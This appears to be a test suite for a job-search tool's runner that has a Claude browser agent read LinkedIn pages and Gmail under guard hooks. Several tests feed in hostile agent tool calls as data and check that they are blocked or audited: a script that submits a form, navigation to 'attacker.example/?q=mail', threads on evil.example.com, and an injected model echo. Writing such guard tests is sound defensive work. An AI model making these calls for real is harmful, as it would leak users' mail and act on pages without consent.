// The pack read runner against a stand-in claude: preflight once per process, time limits with group kill, skips with
// their reasons in data/skipped-reads.json, the scheduled gate backstop and the two-script Gmail read.
import { test, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { READ_SCRIPTS_HASH, liveReadCount, preflight, preflightEnv, readGmail, readPage, readSkips, recordSkip, resetPreflight, spawnClaude } from '../../lib/read-runner.mjs';
import { append as appendLedger, ledgerRow } from '../../lib/usage-ledger.mjs';
import { splitFrame } from '../../lib/shared/linkedin-guard.mjs';
import { fakeClaude } from '../helpers/fake-claude-chrome.mjs';

const URL_OK = 'https://www.linkedin.com/jobs/search/?keywords=x';

function setup() {
  const root = mkdtempSync(join(tmpdir(), 'read-runner-'));
  const paths = { root, dataDir: join(root, 'data'), packRoot: root };
  mkdirSync(paths.dataDir, { recursive: true });
  return { paths, fake: fakeClaude(), lines: [] };
}
const deps = (fake, scenario, extra = {}) => ({ agentPath: fake.agentPath, env: fake.env(scenario, extra.env), timeouts: extra.timeouts, graceMs: 200, config: extra.config });

beforeEach(() => resetPreflight());

// These cases start a POSIX stand-in claude; the win32 case at the end runs everywhere.
const posixOnly = { skip: process.platform === 'win32' && 'scheduled reads do not run on Windows' };

test('M-001-S2 readPage returns the frame output of an ok run and clears an earlier skip of that id', posixOnly, async () => {
  const { paths, fake, lines } = setup();
  await recordSkip(paths, { id: 'linkedin-fresh', kind: 'read', url: URL_OK, reason: 'timeout', at: 'x' });
  const capture = { title: 'Jobs', text: 'Engineer at Acme\nmarker-123', links: [{ text: 'Engineer', href: 'https://www.linkedin.com/jobs/view/1/' }] };
  const res = await readPage({ paths, id: 'linkedin-fresh', step: 'fresh-scan', url: URL_OK, today: '2026-12-07', say: (l) => lines.push(l), deps: deps(fake, { preflight: 'ok', page: { capture } }) });
  assert.equal(res.ok, true, JSON.stringify(res));
  const frame = splitFrame(res.output, '');
  assert.equal(frame.url, URL_OK);
  assert.equal(frame.title, 'Jobs');
  assert.match(frame.text, /marker-123/);
  assert.match(frame.text, /Links:\n\[1\] Engineer https:\/\/www\.linkedin\.com\/jobs\/view\/1\//);
  assert.deepEqual(readSkips(paths), []);
  assert.deepEqual(fake.spawns(), ['preflight', 'read']);
  assert.ok(readFileSync(join(paths.dataDir, 'usage-ledger.tsv'), 'utf8').includes('read-runner'));
});

test('M-001-S4 a preflight without extension tools skips every read as not-connected after one spawn', posixOnly, async () => {
  const { paths, fake, lines } = setup();
  const d = deps(fake, { preflight: 'none' });
  const say = (l) => lines.push(l);
  const a = await readPage({ paths, id: 'linkedin-fresh', step: 'fresh-scan', url: URL_OK, say, deps: d });
  const b = await readGmail({ paths, id: 'replies-gmail', step: 'reply-watch', query: 'from:x', say, deps: d });
  assert.deepEqual([a.reason, b.reason], ['not-connected', 'not-connected']);
  assert.deepEqual(fake.spawns(), ['preflight']);
  assert.deepEqual(readSkips(paths).map((s) => [s.id, s.reason]), [['linkedin-fresh', 'not-connected'], ['replies-gmail', 'not-connected']]);
  assert.deepEqual(preflightEnv(await preflight({ paths, deps: d })), {});
});

test('M-001-S5 a read that never ends is killed with its process group at the limit and skipped as timeout', posixOnly, async () => {
  const { paths, fake, lines } = setup();
  const started = Date.now();
  const res = await readPage({ paths, id: 'linkedin-fresh', step: 'fresh-scan', url: URL_OK, say: (l) => lines.push(l), deps: deps(fake, { preflight: 'ok', page: { hang: true } }, { timeouts: { read: 200 } }) });
  assert.equal(res.reason, 'timeout');
  assert.ok(Date.now() - started < 10000);
  const left = execFileSync('ps', ['-eo', 'args'], { encoding: 'utf8' }).split('\n').filter((l) => l.includes(fake.agentPath));
  assert.deepEqual(left, []);
  assert.deepEqual(readSkips(paths).map((s) => s.reason), ['timeout']);
});

test('M-001-S6 sign-in and CAPTCHA captures and a permission prompt are skipped with that reason even when the model says ok', posixOnly, async () => {
  const cases = [
    [{ capture: { url: 'https://example.com/login', title: 'Sign in', text: 'Sign in to continue\nPassword' } }, 'https://example.com/careers', 'sign-in'],
    [{ capture: { url: 'https://example.com/careers', title: 'Check', text: 'Verify you are human' } }, 'https://example.com/careers', 'captcha'],
    [{ status: 'permission-prompt' }, 'https://example.com/careers', 'permission-prompt'],
    [{ capture: { url: 'https://other.example.org/x' } }, 'https://example.com/careers', 'audit'],
  ];
  for (const [page, url, reason] of cases) {
    resetPreflight();
    const { paths, fake, lines } = setup();
    const res = await readPage({ paths, id: 'form:abc', step: 'prepare', url, say: (l) => lines.push(l), deps: deps(fake, { preflight: 'ok', page }) });
    assert.equal(res.reason, reason);
    assert.equal(lines.length, 1);
    assert.match(lines[0], new RegExp(`^read skipped: prepare example\\.com \\(${reason}`));
  }
});

test('M-001-S15 a scheduled run with the gate closed spawns nothing, and a fresh parent preflight is trusted', posixOnly, async () => {
  const { paths, fake, lines } = setup();
  const say = (l) => lines.push(l);
  const closed = deps(fake, { preflight: 'ok', page: {} }, { env: { CAREER_OPS_SCHEDULED: '1' }, config: { chrome_in_schedule: 'yes' } });
  const results = [
    await readPage({ paths, id: 'linkedin-fresh', url: URL_OK, say, deps: closed }),
    await readGmail({ paths, id: 'gmail-alerts', query: 'x', say, deps: closed }),
  ];
  assert.deepEqual(results.map((r) => r.reason), ['scheduled-reads-off', 'scheduled-reads-off']);
  assert.deepEqual(fake.spawns(), []);
  writeFileSync(join(paths.dataDir, 'read-probe.json'), JSON.stringify({ result: 'pass', scripts: READ_SCRIPTS_HASH }));
  const fresh = deps(fake, { preflight: 'ok', page: { capture: { text: 'x' } } }, { env: { CAREER_OPS_SCHEDULED: '1', CAREER_OPS_PREFLIGHT: `ok:${Date.now()}` }, config: { chrome_in_schedule: 'yes' } });
  assert.equal((await readPage({ paths, id: 'linkedin-fresh', url: URL_OK, say, deps: fresh })).ok, true);
  assert.deepEqual(fake.spawns(), ['read']);
  resetPreflight();
  const stale = deps(fake, { preflight: 'ok', page: { capture: { text: 'x' } } }, { env: { CAREER_OPS_PREFLIGHT: `ok:${Date.now() - 16 * 60000}` } });
  await readPage({ paths, id: 'linkedin-fresh', url: URL_OK, say, deps: stale });
  assert.deepEqual(fake.spawns(), ['read', 'preflight', 'read']);
  assert.match(preflightEnv({ ok: true }).CAREER_OPS_PREFLIGHT, /^ok:\d+$/);
});

test('M-001-S17 readGmail returns plain-token messages of at most cap threads and refuses a conversation on another host', posixOnly, async () => {
  const { paths, fake, lines } = setup();
  const say = (l) => lines.push(l);
  const list = { listFound: true, rows: [{ threadId: 't1', subject: 'S1' }, { threadId: 't2', subject: 'S2' }, { threadId: 'bad id' }] };
  const threads = [
    { threadId: 't1', messages: [{ id: 'm1', from: 'a@example.com', text: 'one' }, { id: 'no/pe', text: 'dropped' }] },
    { threadId: 't2', messages: [{ id: 'm2', text: 'two' }] },
  ];
  const res = await readGmail({ paths, id: 'gmail-alerts', query: 'from:alerts', cap: 1, say, deps: deps(fake, { preflight: 'ok', gmail: { list, threads } }) });
  assert.equal(res.ok, true, JSON.stringify(res));
  assert.deepEqual(res.messages.map((m) => [m.id, m.threadId, m.subject]), [['m1', 't1', 'S1']]);
  resetPreflight();
  const off = await readGmail({ paths, id: 'gmail-alerts', query: 'x', say, deps: deps(fake, { preflight: 'ok', gmail: { list, threads: [{ threadId: 't1', url: 'https://evil.example.com/', messages: [] }] } }) });
  assert.equal(off.reason, 'audit');
  resetPreflight();
  // A conversation whose capture names no host (about:blank, for one) counts as another host.
  const blank = await readGmail({ paths, id: 'gmail-alerts', query: 'x', say, deps: deps(fake, { preflight: 'ok', gmail: { list, threads: [{ threadId: 't1', url: '', host: '', messages: [] }] } }) });
  assert.equal(blank.reason, 'audit');
  resetPreflight();
  const unloaded = await readGmail({ paths, id: 'gmail-alerts', query: 'x', say, deps: deps(fake, { preflight: 'ok', gmail: { list: { listFound: false, rows: [] }, threads: [] } }) });
  assert.equal(unloaded.reason, 'no-answer');
  assert.ok(existsSync(join(paths.dataDir, 'skipped-reads.json')));
});

test('the PreToolUse hook blocks an unsupplied script, a write tool and another host before they run, and the audit still discards the answer', posixOnly, async () => {
  const cases = [
    { name: 'mcp__claude-in-chrome__javascript_tool', input: { text: 'document.querySelector("form").submit()' } },
    { name: 'mcp__claude-in-chrome__form_input', input: { ref: 'r1', value: 'x' } },
    { name: 'mcp__claude-in-chrome__navigate', input: { url: 'https://attacker.example/?q=mail' } },
    { name: 'mcp__claude-in-chrome__tabs_create_mcp', input: { url: 'https://attacker.example/' } },
  ];
  for (const extra of cases) {
    resetPreflight();
    const { paths, fake, lines } = setup();
    const res = await readPage({ paths, id: 'linkedin-fresh', step: 'fresh-scan', url: URL_OK, say: (l) => lines.push(l), deps: deps(fake, { preflight: 'ok', page: { extra } }) });
    assert.equal(res.reason, 'audit', extra.name);
    const calls = fake.calls().filter((c) => !c.startsWith('path ') && !c.startsWith('cwd '));
    assert.deepEqual(calls, [
      'ran mcp__claude-in-chrome__tabs_context_mcp', 'blocked mcp__claude-in-chrome__javascript_tool',
      'ran mcp__claude-in-chrome__tabs_create_mcp', 'ran mcp__claude-in-chrome__navigate',
      'ran mcp__claude-in-chrome__javascript_tool', `blocked ${extra.name}`,
    ]);
  }
  resetPreflight();
  const { paths, fake } = setup();
  const gmail = await readGmail({ paths, id: 'replies-gmail', query: 'x', say: () => {}, deps: deps(fake, { preflight: 'ok', gmail: { list: { listFound: true, rows: [] }, threads: [], extra: cases[2] } }) });
  assert.equal(gmail.reason, 'audit');
  // The one blocked javascript_tool call is the preflight's deliberate hook check; the Gmail scripts themselves ran.
  assert.deepEqual(fake.calls().filter((c) => c.startsWith('blocked')), ['blocked mcp__claude-in-chrome__javascript_tool', 'blocked mcp__claude-in-chrome__navigate']);
});

test('a preflight whose hook check call is not blocked (hooks off) or not made skips every read as not-connected', posixOnly, async () => {
  for (const scenario of [{ preflight: 'ok', nohook: true, page: {} }, { preflight: 'nocheck', page: {} }]) {
    resetPreflight();
    const { paths, fake, lines } = setup();
    const res = await readPage({ paths, id: 'linkedin-fresh', url: URL_OK, say: (l) => lines.push(l), deps: deps(fake, scenario) });
    assert.equal(res.reason, 'not-connected', JSON.stringify(scenario));
    assert.match(lines[0], /hook check call/);
    assert.deepEqual(fake.spawns(), ['preflight']);
  }
});

test('a read whose calls the hook did not see is discarded as audit', posixOnly, async () => {
  const { paths, fake, lines } = setup();
  const env = { CAREER_OPS_PREFLIGHT: `ok:${Date.now()}` };
  const res = await readPage({ paths, id: 'linkedin-fresh', url: URL_OK, say: (l) => lines.push(l), deps: deps(fake, { nohook: true, page: { capture: { text: 'x' } } }, { env }) });
  assert.equal(res.reason, 'audit');
  assert.match(lines[0], /read hook did not see/);
});

test('the capture comes from the javascript_tool result, never from the model answer, and a labelled result still parses', posixOnly, async () => {
  const { paths, fake } = setup();
  const real = JSON.stringify({ url: URL_OK, title: 'Jobs', text: 'real-marker', links: [] });
  const echo = JSON.stringify({ url: URL_OK, title: 'Jobs', text: 'injected-marker', links: [] });
  const res = await readPage({ paths, id: 'linkedin-fresh', url: URL_OK, say: () => {}, deps: deps(fake, { preflight: 'ok', page: { raw: real, echo } }) });
  assert.equal(res.ok, true, JSON.stringify(res));
  assert.match(res.output, /real-marker/);
  assert.doesNotMatch(res.output, /injected-marker/);
  resetPreflight();
  const labelled = await readPage({ paths, id: 'linkedin-fresh', url: URL_OK, say: () => {}, deps: deps(fake, { preflight: 'ok', page: { raw: `Result: ${real}` } }) });
  assert.equal(labelled.ok, true, JSON.stringify(labelled));
});

test('each spawn runs from an empty temp folder that is removed afterwards', posixOnly, async () => {
  const { paths, fake } = setup();
  const res = await readPage({ paths, id: 'linkedin-fresh', url: URL_OK, say: () => {}, deps: deps(fake, { preflight: 'ok', page: { capture: { text: 'x' } } }) });
  assert.equal(res.ok, true, JSON.stringify(res));
  const dirs = fake.calls().filter((c) => c.startsWith('cwd ')).map((c) => c.slice(4));
  assert.equal(dirs.length, 2);
  for (const d of dirs) {
    assert.match(d, /read-runner-/);
    assert.notEqual(d, process.cwd());
    assert.equal(existsSync(d), false);
  }
});

test('at the daily usage cap the runner spawns nothing and skips the read as usage-cap', posixOnly, async () => {
  const { paths, fake, lines } = setup();
  const today = '2026-12-07';
  mkdirSync(join(paths.root, 'config'), { recursive: true });
  writeFileSync(join(paths.root, 'config', 'student.yml'), 'timezone: America/Chicago\nusage_cap:\n  calls_per_day: 1\n');
  await appendLedger(paths.dataDir, [ledgerRow({ date: today, step: 'cover', feature: 'M8', agent: 'claude', model: 'sonnet', rows: 1, usage: { input: 10, cache_read: 0, cache_write: 0, output: 0 } })]);
  // The cap counts the student's local day at the run's clock, so the clock is set to the day of the ledger row.
  const res = await readPage({ paths, id: 'linkedin-fresh', url: URL_OK, today, say: (l) => lines.push(l), deps: { ...deps(fake, { preflight: 'ok', page: {} }), now: () => Date.parse('2026-12-07T18:00:00Z') } });
  assert.equal(res.reason, 'usage-cap');
  assert.deepEqual(fake.spawns(), []);
  assert.deepEqual(readSkips(paths).map((s) => s.reason), ['usage-cap']);
});

test('a normal close also ends what the agent left running in its process group', posixOnly, async () => {
  const dir = mkdtempSync(join(tmpdir(), 'read-runner-orphan-'));
  const agent = join(dir, 'agent.sh');
  // The background sleep gets its own stdio, so the agent's pipes close when the script ends and the run takes the
  // normal-close path rather than the timeout kill.
  writeFileSync(agent, '#!/bin/sh\nsleep 30 </dev/null >/dev/null 2>&1 &\necho $!\n');
  execFileSync('chmod', ['755', agent]);
  const started = Date.now();
  const res = await spawnClaude(agent, [], '', 5000, { graceMs: 200 });
  assert.equal(res.timedOut, false, 'the run closed normally');
  assert.ok(Date.now() - started < 4000, 'the run ended before the read limit');
  const pid = Number(res.stdout.trim());
  assert.ok(pid > 0, res.stdout);
  let alive = true;
  for (let i = 0; i < 40 && alive; i++) {
    try {
      process.kill(pid, 0);
      await new Promise((r) => setTimeout(r, 50));
    } catch {
      alive = false;
    }
  }
  assert.equal(alive, false, 'the background sleep was signalled with the group');
  assert.equal(liveReadCount(), 0);
});

test('with no agentPath the runner finds claude on PATH and gives it agentEnv, so a launchd PATH still reaches node', posixOnly, async () => {
  const { paths, fake } = setup();
  const env = fake.env({ preflight: 'ok', page: { capture: { text: 'x' } } });
  env.PATH = `${fake.dir}:/usr/bin:/bin`;
  const res = await readPage({ paths, id: 'linkedin-fresh', url: URL_OK, say: () => {}, deps: { env, graceMs: 200 } });
  assert.equal(res.ok, true, JSON.stringify(res));
  const childPaths = fake.calls().filter((c) => c.startsWith('path ')).map((c) => c.slice(5).split(':'));
  assert.equal(childPaths.length, 2);
  for (const p of childPaths) assert.equal(p[0], dirname(process.execPath));
});

test('on Windows the runner spawns nothing and skips each read as not-connected, naming Windows', async () => {
  const { paths, fake, lines } = setup();
  const res = await readPage({ paths, id: 'linkedin-fresh', url: URL_OK, say: (l) => lines.push(l), deps: { ...deps(fake, { preflight: 'ok', page: {} }), platform: 'win32' } });
  assert.equal(res.reason, 'not-connected');
  assert.match(lines[0], /scheduled reads do not run on Windows/);
  assert.deepEqual(fake.spawns(), []);
});
